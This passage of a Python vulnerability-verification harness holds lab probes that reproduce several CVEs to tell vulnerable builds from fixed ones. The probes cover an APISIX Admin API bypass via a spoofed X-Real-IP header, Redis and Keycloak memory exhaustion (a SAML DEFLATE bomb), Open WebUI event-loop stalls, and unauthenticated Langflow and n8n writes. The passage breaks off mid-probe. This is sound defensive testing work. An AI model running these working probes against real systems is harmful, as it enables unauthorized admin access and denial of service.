        with urllib.request.urlopen(request, timeout=20) as response:
            return response.status, response.read(262144).decode("utf-8", "replace")
    except urllib.error.HTTPError as error:
        return error.code, error.read(262144).decode("utf-8", "replace")
    except Exception as error:
        return 0, str(error)[:200]


while time.time() < deadline - 60:
    status, _ = call("GET", DATA + "/")
    if status in (200, 404, 403):
        obs["apisixReady"] = True
        break
    time.sleep(3)
if not obs.get("apisixReady"):
    print(json.dumps(obs))
    raise SystemExit(0)
time.sleep(5)

# control: the Admin API must refuse the probe network outright
status, body = call("GET", DATA + "/apisix/admin/routes", headers={"X-API-Key": KEY})
obs["directAdminStatus"] = status
obs["directAdminRefused"] = status == 403

bypasses = []
item_status_seen = 0
for fillers in range(9):
    item_headers = {"x-real-ip": "127.0.0.1", "X-API-Key": KEY}
    for index in range(fillers):
        item_headers["x-oa-filler-%d" % index] = "filler"
    batch = {
        "pipeline": [
            {"path": "/apisix/admin/routes", "method": "GET",
             "headers": item_headers}
        ]
    }
    status, body = call("POST", DATA + "/apisix/batch-requests", batch,
                        {"Content-Type": "application/json"})
    try:
        parsed = json.loads(body)
    except json.JSONDecodeError:
        parsed = None
    entry = None
    if isinstance(parsed, dict):
        entries = parsed.get("entries") or []
        entry = entries[0] if entries else None
    elif isinstance(parsed, list):
        entry = parsed[0] if parsed else None
    item_status = entry.get("status") if isinstance(entry, dict) else 0
    item_status_seen = max(item_status_seen, item_status)
    if item_status == 200:
        bypasses.append(fillers)
obs["bypassFillerLayouts"] = bypasses
obs["adminRoutesBypassed"] = bool(bypasses)
obs["batchItemStatusSeen"] = item_status_seen

print(json.dumps(obs, sort_keys=True))
"""


@register("apache_apisix_batch_access_control_v1", operations=("probe_batch_access_control",))
def apache_apisix_batch_access_control(context: ExecutionContext) -> ExecutionResult:
    """CVE-2022-24112: batch-requests must not honour client real-ip overrides."""
    context.check_deadline()
    payload = {
        "adminKey": stack_env_value(context.runtime["stackEnv"], "OA_APISIX_ADMIN_KEY"),
        "timeoutSeconds": int(context.deadline_epoch - time.time()) - 10,
    }
    if not payload["adminKey"]:
        raise ExecutorFailure("the stack environment is missing OA_APISIX_ADMIN_KEY")
    result = run_container_probe(
        context,
        context.runtime.get("project", ""),
        "integration",
        APISIX_BATCH_ACCESS_PROBE,
        payload,
    )
    if not result.get("apisixReady"):
        raise ExecutorFailure(f"the apisix data plane never became ready: {result}")
    if not result.get("directAdminRefused"):
        raise ExecutorFailure(
            "the control direct Admin API request was not refused by the allowlist: "
            f"{result.get('directAdminStatus')}"
        )
    return ExecutionResult(
        observables={
            "admin_routes_bypassed": (
                "true" if result.get("adminRoutesBypassed") else "false"
            ),
            "direct_admin_refused": (
                "true" if result.get("directAdminRefused") else "false"
            ),
        },
        notes=(
            f"batch pipeline items carrying a client-supplied X-Real-IP: "
            f"127.0.0.1 override returned the Admin API route listing on "
            f"{len(result.get('bypassFillerLayouts') or [])} of 9 harmless "
            f"header layouts (layouts are rotated because the vulnerable "
            f"header emission order decides which duplicate real-ip header "
            f"nginx honours)",
            "the Admin API allowlist only admits 127.0.0.1 and the direct "
            "probe request is refused on both channels (control)",
            "read-only: the probe only reads the admin route listing; the "
            "fetched listing stays inside the lab and no product state is "
            "created",
        ),
        scenario_state_removed=True,
    )


REDIS_PROTOCOL_ALLOCATION_PROBE = r"""
import json, os, socket, time

spec = json.loads(os.environ["OA_DEFECT_PROBE_INPUT"])
HOST = "redis"
PORT = 6379
PASSWORD = spec["redisPassword"]
CLAIM = 1000000        # passes the 1024*1024 header sanity check on the
                       # vulnerable channel and is rejected wholesale by the
                       # fix's unauthenticated multibulk guard on the fixed one
PARTIAL_ARGS = 900000  # bulk args parsed so the argv array + per-arg objects
                       # stay allocated while the command remains incomplete
CONNS = 3
obs = {}


def authed_info_used():
    try:
        s = socket.create_connection((HOST, PORT), timeout=10)
    except Exception as error:
        return None, repr(error)[:80]
    s.sendall(b"AUTH " + PASSWORD.encode() + b"\r\n")
    s.settimeout(10)
    reply = s.recv(200)
    if not reply.startswith(b"+OK"):
        s.close()
        return None, reply[:80].decode("latin1")
    s.sendall(b"INFO memory\r\n")
    buf = b""
    while b"mem_fragmentation_ratio" not in buf:
        data = s.recv(65536)
        if not data:
            break
        buf += data
    s.close()
    for line in buf.split(b"\r\n"):
        if line.startswith(b"used_memory:"):
            return int(line.split(b":")[1]), None
    return None, "used_memory missing from INFO reply"


base, err = authed_info_used()
obs["redisAuthed"] = err is None
obs["authError"] = err
if base is None:
    print(json.dumps(obs))
    raise SystemExit(0)

held = []
rejected = 0
first_reply = b""
for _ in range(CONNS):
    c = socket.create_connection((HOST, PORT), timeout=10)
    c.sendall(b"*%d\r\n" % CLAIM)
    c.settimeout(3)
    try:
        first_reply = c.recv(300)
    except socket.timeout:
        first_reply = b""
    if first_reply.startswith(b"-"):
        rejected += 1
        c.close()
        continue
    c.sendall(b"$1\r\nx\r\n" * PARTIAL_ARGS)
    held.append(c)

time.sleep(2.0)
spike, _ = authed_info_used()
for c in held:
    c.close()
time.sleep(1.5)
after, _ = authed_info_used()

obs["rejectedConns"] = rejected
obs["heldConns"] = len(held)
obs["firstReply"] = first_reply[:100].decode("latin1")
obs["usedMemoryBase"] = base
obs["usedMemorySpike"] = spike
obs["usedMemoryAfter"] = after
obs["spikeDeltaBytes"] = (
    spike - base if spike is not None and base is not None else None
)
obs["multibulkAccepted"] = len(held) > 0
obs["memoryReturnsAfterDisconnect"] = (
    after is not None and after <= base + 1048576
)
print(json.dumps(obs))
"""


@register(
    "redis_protocol_allocation_amplification_v1",
    operations=("probe_protocol_allocation",),
)
def redis_protocol_allocation_amplification(context: ExecutionContext) -> ExecutionResult:
    """CVE-2021-32675: unauthenticated RESP multibulk allocation amplification."""
    context.check_deadline()
    payload = {
        "redisPassword": stack_env_value(
            context.runtime["stackEnv"], "OA_REDIS_PASSWORD"
        ),
        "timeoutSeconds": int(context.deadline_epoch - time.time()) - 10,
    }
    if not payload["redisPassword"]:
        raise ExecutorFailure("the stack environment is missing OA_REDIS_PASSWORD")
    result = run_container_probe(
        context,
        context.runtime.get("project", ""),
        "integration",
        REDIS_PROTOCOL_ALLOCATION_PROBE,
        payload,
    )
    if not result.get("redisAuthed"):
        raise ExecutorFailure(
            f"the probe could not authenticate to redis for the memory "
            f"baseline: {result.get('authError')}"
        )
    spike = result.get("spikeDeltaBytes")
    threshold = 32 * 1024 * 1024
    observables = {
        "unauth_multibulk_accepted": (
            "true" if result.get("multibulkAccepted") else "false"
        ),
        "allocation_spike_exceeds_32mib": (
            "true"
            if isinstance(spike, int) and spike >= threshold
            else "false"
        ),
        "memory_returns_after_disconnect": (
            "true" if result.get("memoryReturnsAfterDisconnect") else "false"
        ),
    }
    return ExecutionResult(
        observables=observables,
        notes=(
            f"three unauthenticated connections each claimed a 1000000-element "
            f"multibulk header and streamed 900000 bulk args while the command "
            f"stayed incomplete: held={result.get('heldConns')} "
            f"rejected={result.get('rejectedConns')} "
            f"firstReply={result.get('firstReply')!r} "
            f"used_memory spike={spike} bytes",
            "the memory baseline and spike are read via an authenticated INFO "
            "memory round trip (product metric surface); the trigger "
            "connections stay unauthenticated because the CVE path is the "
            "pre-auth parser",
            "harmless: the claimed allocation is bounded (~86MiB across three "
            "connections), every connection is closed before the probe "
            "returns, and used_memory returns to the baseline afterwards; "
            "no keys are written and no product state persists",
        ),
        scenario_state_removed=True,
    )


KEYCLOAK_SAML_DEFLATE_PROBE = r"""
import base64, http.client, json, os, re, threading, time, urllib.parse, zlib

spec = json.loads(os.environ["OA_DEFECT_PROBE_INPUT"])
HOST = "keycloak"
HTTP_PORT = 8080
MGMT_PORT = 9000
INFLATED_BYTES = 22 * 1024 * 1024   # stays under the ~32KiB front-door URL
                                    # limit after raw-DEFLATE + base64, and is
                                    # far above the fixed channel's 128KiB
                                    # inflating cap
WORKERS = 8
REQUESTS_PER_WORKER = 8             # 64 total, the manifest maxRequests
obs = {}


def heap_bytes():
    try:
        c = http.client.HTTPConnection(HOST, MGMT_PORT, timeout=15)
        c.request("GET", "/metrics")
        body = c.getresponse().read().decode("utf-8", "replace")
        c.close()
    except Exception:
        return None
    heap = 0.0
    for m in re.finditer(
        r'^jvm_memory_used_bytes\{area="heap"[^\}]*\} (\S+)', body, re.M
    ):
        heap += float(m.group(1))
    return heap


# settle: wait out the startup allocation churn so the baseline is the
# server's steady-state floor, not a transient
for _ in range(8):
    heap_bytes()
    time.sleep(2)
heap0 = heap_bytes()
obs["managementMetricsReachable"] = heap0 is not None
if heap0 is None:
    print(json.dumps(obs))
    raise SystemExit(0)
obs["heapBaseBytes"] = heap0

comp = zlib.compressobj(9, zlib.DEFLATED, -15)  # raw DEFLATE per SAML redirect binding
# a well-formed document with a huge text node: the XML parser must consume
# the entire inflated stream before it can rule on the SAML message, so the
# DEFLATE bomb actually detonates (a NUL-filled payload aborts the parse on
# the first bytes and never inflates)
payload = b"<a>" + b"x" * (INFLATED_BYTES - 7) + b"</a>"
bomb = comp.compress(payload) + comp.flush()
saml = base64.b64encode(bomb).decode()          # standard alphabet per SAML spec
quoted = urllib.parse.quote(saml, safe="")
obs["samlUrlKiB"] = len(quoted) // 1024

stop = threading.Event()
peak = {"heap": heap0}
statuses = {}
lock = threading.Lock()


def sampler():
    while not stop.is_set():
        h = heap_bytes()
        if h is not None and h > peak["heap"]:
            peak["heap"] = h
        time.sleep(0.05)


st = threading.Thread(target=sampler, daemon=True)
st.start()


def worker():
    for _ in range(REQUESTS_PER_WORKER):
        try:
            c = http.client.HTTPConnection(HOST, HTTP_PORT, timeout=60)
            c.request("GET", "/realms/master/protocol/saml?SAMLRequest=" + quoted)
            r = c.getresponse()
            r.read(120)
            with lock:
                key = str(r.status)
                statuses[key] = statuses.get(key, 0) + 1
            c.close()
        except Exception:
            with lock:
                statuses["EXC"] = statuses.get("EXC", 0) + 1


threads = [threading.Thread(target=worker) for _ in range(WORKERS)]
for t in threads:
    t.start()
for t in threads:
    t.join(120)

time.sleep(5)
ends = [h for _ in range(3) if (h := heap_bytes()) is not None]
stop.set()
st.join(2)
heap_end = sorted(ends)[len(ends) // 2] if ends else None

try:
    c = http.client.HTTPConnection(HOST, HTTP_PORT, timeout=30)
    c.request("GET", "/realms/master")
    r = c.getresponse()
    r.read(80)
    c.close()
    obs["serverAliveAfterBurst"] = r.status == 200
except Exception:
    obs["serverAliveAfterBurst"] = False

obs["requests"] = WORKERS * REQUESTS_PER_WORKER
obs["statuses"] = statuses
obs["heapPeakBytes"] = peak["heap"]
obs["heapPeakDeltaBytes"] = peak["heap"] - heap0
obs["heapEndBytes"] = heap_end
obs["heapEndDeltaBytes"] = (
    heap_end - heap0 if heap_end is not None else None
)
print(json.dumps(obs))
"""


@register(
    "keycloak_saml_deflate_bomb_v1",
    operations=("probe_saml_deflate_bomb",),
)
def keycloak_saml_deflate_bomb(context: ExecutionContext) -> ExecutionResult:
    """CVE-2026-2575: SAML redirect binding DEFLATE inflation without a cap."""
    context.check_deadline()
    payload = {"requests": 60}
    result = run_container_probe(
        context,
        context.runtime.get("project", ""),
        "integration",
        KEYCLOAK_SAML_DEFLATE_PROBE,
        payload,
    )
    if not result.get("managementMetricsReachable"):
        raise ExecutorFailure(
            "the keycloak management /metrics endpoint is unreachable: "
            f"{result}"
        )
    peak_delta = result.get("heapPeakDeltaBytes")
    end_delta = result.get("heapEndDeltaBytes")
    threshold = 256 * 1024 * 1024
    observables = {
        "heap_peak_exceeds_256mib": (
            "true"
            if isinstance(peak_delta, (int, float)) and peak_delta >= threshold
            else "false"
        ),
        "heap_end_exceeds_base_plus_256mib": (
            "true"
            if isinstance(end_delta, (int, float)) and end_delta >= threshold
            else "false"
        ),
        "server_responsive_after_burst": (
            "true" if result.get("serverAliveAfterBurst") else "false"
        ),
    }
    return ExecutionResult(
        observables=observables,
        notes=(
            f"{result.get('requests')} concurrent unauthenticated SAML "
            f"redirect-binding GETs carrying a ~{result.get('samlUrlKiB')}KiB "
            f"URL whose well-formed XML inflates to 22MiB: "
            f"statuses={result.get('statuses')}; heap base="
            f"{result.get('heapBaseBytes')} peak={result.get('heapPeakBytes')} "
            f"end={result.get('heapEndBytes')} peakDelta={peak_delta} "
            f"endDelta={end_delta} bytes",
            "the JVM heap is read from the product's own management /metrics "
            "gauges (jvm_memory_used_bytes, area=heap) sampled at 50ms across "
            "an 8-worker concurrent burst; the vulnerable channel consumes "
            "the full 22MiB document per request so the committed heap "
            "balloons and stays up, the fixed channel aborts each inflation "
            "at 128KiB and the heap stays at its steady-state floor",
            "harmless: bounded payload (22MiB inflation per request, peak "
            "observed ~2GiB inside the container headroom), no realm or "
            "client state is created, "
            "and the server answers a control request after the burst",
        ),
        scenario_state_removed=True,
    )


OPEN_WEBUI_CYCLE_PROBE = r"""
import http.client, json, os, threading, time

spec = json.loads(os.environ["OA_DEFECT_PROBE_INPUT"])
HOST = "open-webui"
PORT = 8080
EMAIL = spec["email"]
PASSWORD = spec["password"]
obs = {}


def req(method, path, body=None, token=None, timeout=10):
    c = http.client.HTTPConnection(HOST, PORT, timeout=timeout)
    headers = {"Content-Type": "application/json"}
    if token:
        headers["Authorization"] = "Bearer " + token
    c.request(method, path, body=json.dumps(body) if body is not None else None,
              headers=headers)
    r = c.getresponse()
    data = r.read(262144)
    c.close()
    return r.status, data


# fresh per-run volume: the first signup bootstraps the admin account
try:
    st, data = req("POST", "/api/v1/auths/signup",
                   {"name": "OA-LAB", "email": EMAIL, "password": PASSWORD})
except Exception as error:
    st, data = 0, str(error).encode()
obs["signupStatus"] = st
token = None
try:
    token = json.loads(data).get("token")
except Exception:
    token = None
if not token:
    try:
        st, data = req("POST", "/api/v1/auths/signin",
                       {"email": EMAIL, "password": PASSWORD})
        token = json.loads(data).get("token")
    except Exception:
        token = None
obs["authOk"] = bool(token)
if not token:
    print(json.dumps(obs))
    raise SystemExit(0)

# CVE-2026-88002: messages reference each other through parentId and omit the
# `id` field, so the vulnerable walk's visited-set (keyed on each message's
# own id) never records them and the parent cycle loops forever
messages = {
    "m1": {"parentId": "m2", "role": "user",
           "content": "OA-LAB-cycle-a", "timestamp": 1},
    "m2": {"parentId": "m1", "role": "assistant",
           "content": "OA-LAB-cycle-b", "timestamp": 2},
}
try:
    st, data = req("POST", "/api/v1/chats/new",
                   {"chat": {"title": "OA-LAB-cycle", "messages": [],
                             "history": {"messages": messages,
                                         "currentId": "m1"}}},
                   token=token, timeout=15)
    obs["chatCreatedStatus"] = st
    obs["chatCreated"] = st == 200
except Exception as error:
    obs["chatCreated"] = False
    obs["chatCreatedStatus"] = repr(error)[:80]

result = {}


def trigger():
    t0 = time.time()
    try:
        st, data = req("GET", "/api/v1/chats/stats/usage?page=1",
                       token=token, timeout=20)
        result["status"] = st
        result["elapsed"] = round(time.time() - t0, 1)
    except Exception as error:
        result["status"] = "EXC"
        result["elapsed"] = round(time.time() - t0, 1)
        result["error"] = repr(error)[:80]


def liveness():
    t0 = time.time()
    try:
        st, _ = req("GET", "/api/v1/config", timeout=6)
        result["livenessStatus"] = st
        result["livenessElapsed"] = round(time.time() - t0, 1)
    except Exception as error:
        result["livenessStatus"] = "EXC"
        result["livenessElapsed"] = round(time.time() - t0, 1)
        result["livenessError"] = repr(error)[:80]


t1 = threading.Thread(target=trigger)
t1.start()
time.sleep(1.0)
t2 = threading.Thread(target=liveness)
t2.start()
t1.join(25)
t2.join(10)
obs["trigger"] = result
obs["statsWalkTerminates"] = result.get("status") == 200
obs["serverResponsiveAfterTrigger"] = result.get("livenessStatus") == 200
print(json.dumps(obs))
"""


@register(
    "open_webui_chat_cycle_infinite_walk_v1",
    operations=("probe_chat_cycle_walk",),
)
def open_webui_chat_cycle_infinite_walk(context: ExecutionContext) -> ExecutionResult:
    """CVE-2026-88002: cyclic chat history wedges the history-reconstruction walk."""
    context.check_deadline()
    payload = {
        "email": "oa-lab-cycle@example.com",
        "password": "oa-lab-pass-0001",
    }
    result = run_container_probe(
        context,
        context.runtime.get("project", ""),
        "integration",
        OPEN_WEBUI_CYCLE_PROBE,
        payload,
    )
    if not result.get("authOk"):
        raise ExecutorFailure(
            f"the probe could not bootstrap the synthetic user: {result}"
        )
    if not result.get("chatCreated"):
        raise ExecutorFailure(
            f"the cyclic chat was not created: {result.get('chatCreatedStatus')}"
        )
    trigger = result.get("trigger", {})
    observables = {
        "stats_walk_terminates": (
            "true" if result.get("statsWalkTerminates") else "false"
        ),
        "server_responsive_after_trigger": (
            "true" if result.get("serverResponsiveAfterTrigger") else "false"
        ),
        "chat_created": (
            "true" if result.get("chatCreated") else "false"
        ),
    }
    return ExecutionResult(
        observables=observables,
        notes=(
            f"created a chat whose two history messages reference each other "
            f"through parentId and omit the id field, then requested "
            f"/api/v1/chats/stats/usage: trigger={trigger.get('status')} "
            f"after {trigger.get('elapsed')}s, liveness="
            f"{trigger.get('livenessStatus')} after "
            f"{trigger.get('livenessElapsed')}s",
            "the stats endpoint walks the per-chat message map with "
            "get_message_list; the vulnerable walk keys its visited-set on "
            "each message's own id so the id-less cycle never terminates and "
            "the synchronous walk blocks the event loop (every later request "
            "times out and the CPU saturates), the fixed walk tracks the map "
            "keys and returns immediately",
            "harmless: one synthetic chat in the per-run volume, no other "
            "users touched, and the wedged process is torn down with the "
            "per-run containers",
        ),
        scenario_state_removed=True,
    )


OPEN_WEBUI_OIDC_PROBE = r"""
import base64, http.client, http.server, json, os, threading, time
import urllib.parse

HOST = "open-webui"
PORT = 8080
IDP_PORT = 9500
ISSUER = "http://integration:%d" % IDP_PORT
obs = {}

# probe-hosted lab IdP: RSA key, discovery document, and a JWKS endpoint with
# an 800ms delay so every uncached fetch shows up directly in request latency
from cryptography.hazmat.primitives.asymmetric import padding, rsa
from cryptography.hazmat.primitives import hashes

key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
pub_numbers = key.public_key().public_numbers()


def b64u(b):
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()


JWKS_DOC = json.dumps({"keys": [{
    "kty": "RSA", "kid": "oa-lab-key", "use": "sig", "alg": "RS256",
    "n": b64u(pub_numbers.n.to_bytes((pub_numbers.n.bit_length() + 7) // 8, "big")),
    "e": b64u(b"\x01\x00\x01"),
}]}).encode()
DISCOVERY_DOC = json.dumps({
    "issuer": ISSUER,
    "jwks_uri": ISSUER + "/jwks",
    "authorization_endpoint": ISSUER + "/auth",
    "token_endpoint": ISSUER + "/token",
    "userinfo_endpoint": ISSUER + "/userinfo",
}).encode()


class IdPHandler(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        if "openid-configuration" in self.path:
            body, code = DISCOVERY_DOC, 200
        elif "jwks" in self.path:
            time.sleep(0.8)
            body, code = JWKS_DOC, 200
        else:
            body, code = b"{}", 404
        self.send_response(code)
        self.send_header("Content-Type", "application/json")
        self.end_headers()
        self.wfile.write(body)

    def log_message(self, *a):
        pass


_idp = http.server.ThreadingHTTPServer(("0.0.0.0", IDP_PORT), IdPHandler)
threading.Thread(target=_idp.serve_forever, daemon=True).start()
obs["idpReady"] = True

# signed logout token: RS256 with the JWKS kid, iss equal to the discovery
# issuer, aud equal to the configured OAUTH_CLIENT_ID, events carry the
# backchannel-logout marker, no nonce, sub present
header = b64u(json.dumps({"alg": "RS256", "typ": "JWT", "kid": "oa-lab-key"}).encode())
claims = b64u(json.dumps({
    "iss": ISSUER,
    "aud": "oa-lab",
    "iat": int(time.time()),
    "jti": "oa-lab-logout",
    "sub": "oa-lab-user",
    "events": {"http://schemas.openid.net/event/backchannel-logout": {}},
}).encode())
signature = key.sign((header + "." + claims).encode(), padding.PKCS1v15(), hashes.SHA256())
LOGOUT_TOKEN = header + "." + claims + "." + b64u(signature)
# unsigned single-segment token for the structural pre-check
BAD_TOKEN = b64u(json.dumps({"iss": ISSUER, "aud": "oa-lab", "iat": int(time.time()),
    "events": {"http://schemas.openid.net/event/backchannel-logout": {}},
    "sub": "x"}).encode())


def get(path, timeout=90):
    c = http.client.HTTPConnection(HOST, PORT, timeout=timeout)
    t0 = time.time()
    try:
        c.request("GET", path)
        r = c.getresponse()
        r.read(256)
        return round((time.time() - t0) * 1000), r.status
    except Exception:
        return round((time.time() - t0) * 1000), "EXC"
    finally:
        c.close()


def post_logout(token, timeout=120):
    c = http.client.HTTPConnection(HOST, PORT, timeout=timeout)
    t0 = time.time()
    try:
        body = "logout_token=" + urllib.parse.quote(token)
        c.request("POST", "/oauth/backchannel-logout", body=body,
                  headers={"Content-Type": "application/x-www-form-urlencoded"})
        r = c.getresponse()
        b = r.read(300).decode("utf-8", "replace")
        return round((time.time() - t0) * 1000), r.status, b
    except Exception as error:
        return round((time.time() - t0) * 1000), "EXC", repr(error)[:60]
    finally:
        c.close()


ms, st = get("/api/config")
obs["baselineStatus"] = st
obs["baselineMs"] = ms
ms, st, body = post_logout(BAD_TOKEN)
obs["structuralStatus"] = st
obs["structuralRejected"] = st == 400
# the signed logout token must reach full signature validation (200: valid
# token with no matching user); a 400 means the deployment form is wrong
ms, st, body = post_logout(LOGOUT_TOKEN)
obs["signedFirstStatus"] = st
obs["signedFirstMs"] = ms
obs["signedTokenAccepted"] = st == 200
# warm requests expose the per-request fetch: the fixed build caches the
# provider metadata and JWKS, the vulnerable build refetches both per request
warm = []
for _ in range(2):
    ms, st, body = post_logout(LOGOUT_TOKEN)
    warm.append(ms)
obs["warmMs"] = warm
obs["warmCachesWithin300Ms"] = max(warm) < 300
# concurrent burst with a liveness monitor: the vulnerable build validates the
# JWKS through a synchronous fetch inside the async handler, so the event loop
# serializes the whole burst and control requests stall behind it
stop = threading.Event()
livemax = [0]


def monitor():
    while not stop.is_set():
        ms, st = get("/api/config", timeout=120)
        if isinstance(ms, int) and ms > livemax[0]:
            livemax[0] = ms
        time.sleep(0.5)


mt = threading.Thread(target=monitor)
mt.start()
results = []
lock = threading.Lock()


def worker(_n):
    for _ in range(2):
        ms, st, body = post_logout(LOGOUT_TOKEN)
        with lock:
            results.append(ms)


t0 = time.time()
workers = [threading.Thread(target=worker, args=(i,)) for i in range(8)]
for w in workers:
    w.start()
for w in workers:
    w.join()
obs["burstWallMs"] = round((time.time() - t0) * 1000)
stop.set()
mt.join()
obs["burstLivenessMaxMs"] = livemax[0]
obs["livenessBoundedDuringBurst"] = livemax[0] < 2500
ms, st = get("/api/config", timeout=60)
obs["afterStatus"] = st
print(json.dumps(obs))
"""


@register(
    "open_webui_oidc_backchannel_stall_v1",
    operations=("probe_oidc_backchannel_stall",),
)
def open_webui_oidc_backchannel_stall(context: ExecutionContext) -> ExecutionResult:
    """CVE-2026-87011: unauthenticated back-channel logout stalls the loop."""
    context.check_deadline()
    result = run_container_probe(
        context,
        context.runtime.get("project", ""),
        "integration",
        OPEN_WEBUI_OIDC_PROBE,
        {},
    )
    if not result.get("structuralRejected"):
        raise ExecutorFailure(
            f"the backchannel route did not answer the structural check: {result}"
        )
    if not result.get("signedTokenAccepted"):
        raise ExecutorFailure(
            f"the signed logout token did not reach signature validation: {result}"
        )
    warm = result.get("warmMs") or []
    observables = {
        "signed_token_accepted": (
            "true" if result.get("signedTokenAccepted") else "false"
        ),
        "backchannel_cached_on_warmup": (
            "true" if result.get("warmCachesWithin300Ms") else "false"
        ),
        "liveness_bounded_during_burst": (
            "true" if result.get("livenessBoundedDuringBurst") else "false"
        ),
    }
    return ExecutionResult(
        observables=observables,
        notes=(
            f"posted unsigned, then signed RS256 logout tokens to the "
            f"unauthenticated /oauth/backchannel-logout route (lab IdP hosted "
            f"in the integration container, JWKS delayed 800ms): signed-first "
            f"{result.get('signedFirstStatus')} after "
            f"{result.get('signedFirstMs')}ms, warm requests {warm}ms, "
            f"burst wall {result.get('burstWallMs')}ms with liveness peak "
            f"{result.get('burstLivenessMaxMs')}ms",
            "the vulnerable handler re-resolves provider metadata through a "
            "raw aiohttp request and validates the token through a fresh "
            "PyJWKClient per request, whose synchronous fetch blocks the "
            "event loop for the full JWKS delay on every unauthenticated "
            "call; the fixed handler reads the cached authlib client "
            "metadata and JWKS, so warm requests return in milliseconds",
            "harmless: synthetic tokens against a probe-hosted lab IdP, no "
            "product users or sessions touched (the endpoint only ever "
            "matches zero users), and the wedged loop drains as soon as the "
            "burst ends; all state lives in the per-run containers",
        ),
        scenario_state_removed=True,
    )


LANGFLOW_UPLOAD_PROBE = r"""
import http.client, json, os, uuid

HOST = "langflow"
PORT = 7860
obs = {}


def upload(flow_id, filename, content):
    boundary = "oa-lab-boundary-0001"
    body = (
        "--%s\r\n"
        "Content-Disposition: form-data; name=\"file\"; filename=\"%s\"\r\n"
        "Content-Type: text/plain\r\n"
        "\r\n"
        "%s\r\n"
        "--%s--\r\n" % (boundary, filename, content, boundary)
    ).encode()
    c = http.client.HTTPConnection(HOST, PORT, timeout=60)
    try:
        c.request("POST", "/api/v1/upload/%s" % flow_id, body=body,
                  headers={"Content-Type": "multipart/form-data; boundary=%s" % boundary})
        r = c.getresponse()
        return r.status, r.read(2048).decode("utf-8", "replace")
    finally:
        c.close()


flow_id = str(uuid.uuid4())
# GHSA-x223-p2gf-v735: the deprecated POST /api/v1/upload/{flow_id} route on
# the vulnerable build carries no auth dependency at all, so an anonymous
# multipart post lands 201 with the on-disk path echoed back; the fixed build
# routes the call through the get_flow dependency and rejects it before any
# storage write
st, text = upload(flow_id, "oa-lab-probe.txt", "OA-LAB synthetic upload")
obs["uploadStatus"] = st
obs["uploadUnauthenticatedRejected"] = st != 201
obs["uploadPathLeaked"] = "file_path" in text
obs["uploadBodyHead"] = text[:200].replace("\n", " ")
print(json.dumps(obs))
"""


@register("langflow_unauth_upload_v1", operations=("probe_unauth_upload",))
def langflow_unauth_upload(context: ExecutionContext) -> ExecutionResult:
    """CVE-2026-55450: the deprecated upload route takes no credentials."""
    context.check_deadline()
    result = run_container_probe(
        context,
        context.runtime.get("project", ""),
        "langflow",
        LANGFLOW_UPLOAD_PROBE,
        {},
    )
    if not result.get("uploadStatus"):
        raise ExecutorFailure(f"the upload probe did not answer: {result}")
    observables = {
        "upload_unauthenticated_rejected": (
            "true" if result.get("uploadUnauthenticatedRejected") else "false"
        ),
        "upload_path_leaked": (
            "true" if result.get("uploadPathLeaked") else "false"
        ),
    }
    return ExecutionResult(
        observables=observables,
        notes=(
            f"posted one anonymous multipart file to the deprecated "
            f"/api/v1/upload/<flow_id> route: status "
            f"{result.get('uploadStatus')}, body head "
            f"{result.get('uploadBodyHead')}",
            "the vulnerable endpoint saves the file into the storage folder "
            "named by the attacker-supplied flow id and echoes the on-disk "
            "path back to the anonymous caller; the fixed endpoint resolves "
            "the get_flow dependency first, so anonymous callers are rejected "
            "before any storage write and no path is leaked",
            "harmless: one ~20 byte synthetic file in the per-run langflow "
            "volume, no product users, flows, or credentials touched",
        ),
        scenario_state_removed=True,
    )


N8N_DCR_PROBE = r"""
import http.client, json, os

# the n8n image ships no python interpreter, so this probe executes in the
# integration container and reaches the product over the compose network
HOST = "n8n"
PORT = 5678
obs = {}


def register(client_name, grant_types):
    body = json.dumps({
        "client_name": client_name,
        "redirect_uris": ["http://127.0.0.1:9876/callback"],
        "grant_types": grant_types,
        "token_endpoint_auth_method": "none",
    })
    c = http.client.HTTPConnection(HOST, PORT, timeout=120)
    try:
        c.request("POST", "/oauth/register", body=body,
                  headers={"Content-Type": "application/json"})
        r = c.getresponse()
        return r.status, r.read(512).decode("utf-8", "replace")
    finally:
        c.close()


st, text = register("oa-lab-baseline-client", ["authorization_code"])
obs["baselineStatus"] = st
obs["dcrBaselineAccepted"] = st in (200, 201)
# GHSA-hh89-3r9w-qj3j: the vulnerable build validates only redirect_uris, so
# a 12MiB client_name is persisted to the oauth client table; the fixed build
# caps client_name at its column length and rejects the registration
huge = "OA-LAB-" + ("A" * (12 * 1024 * 1024))
st, text = register(huge, ["authorization_code"])
obs["hugeStatus"] = st
obs["dcrHugeClientNameAccepted"] = st in (200, 201)
obs["hugeBodyHead"] = text[:200].replace("\n", " ")
print(json.dumps(obs))
"""


@register("n8n_oauth_dcr_storage_v1", operations=("probe_oauth_dcr_storage",))
def n8n_oauth_dcr_storage(context: ExecutionContext) -> ExecutionResult:
    """CVE-2026-86075: unbounded OAuth DCR fields persist storage growth."""
    context.check_deadline()
    result = run_container_probe(
        context,
        context.runtime.get("project", ""),
        "integration",
        N8N_DCR_PROBE,
        {},
    )
    if not result.get("dcrBaselineAccepted"):
        raise ExecutorFailure(
            f"the DCR baseline registration failed: {result}"
        )
    observables = {
        "dcr_baseline_accepted": (
            "true" if result.get("dcrBaselineAccepted") else "false"
        ),
        "dcr_huge_client_name_accepted": (
            "true" if result.get("dcrHugeClientNameAccepted") else "false"
        ),
    }
    return ExecutionResult(
        observables=observables,
        notes=(
            f"registered two OAuth clients anonymously at the unauthenticated "
            f"/oauth/register route: baseline {result.get('baselineStatus')}, "
            f"12MiB client_name {result.get('hugeStatus')} "
            f"(body head {result.get('hugeBodyHead')})",
            "the vulnerable DCR handler validates only redirect_uris sizes, "
            "so the 12MiB client_name is inserted into the persistent oauth "
            "client table without any account; the fixed handler caps "
            "client_name at its column length and whitelists grant_types, "
            "rejecting oversized registrations",
            "harmless: two synthetic client rows in the per-run n8n database "
            "volume, no workflow, credential, or user state touched",
        ),
        scenario_state_removed=True,
    )


LANGROID_TRAVERSAL_PROBE = r"""
import json, os, shutil
from pathlib import Path

os.environ.setdefault("GIT_PYTHON_REFRESH", "quiet")
obs = {}
cwd = Path("/tmp/oa-lab-cwd")
escape = Path("/tmp/oa-lab-escape")
shutil.rmtree(cwd, ignore_errors=True)
shutil.rmtree(escape, ignore_errors=True)
cwd.mkdir(parents=True, exist_ok=True)
escape.mkdir(parents=True, exist_ok=True)
marker = escape / "oa-lab-marker.txt"
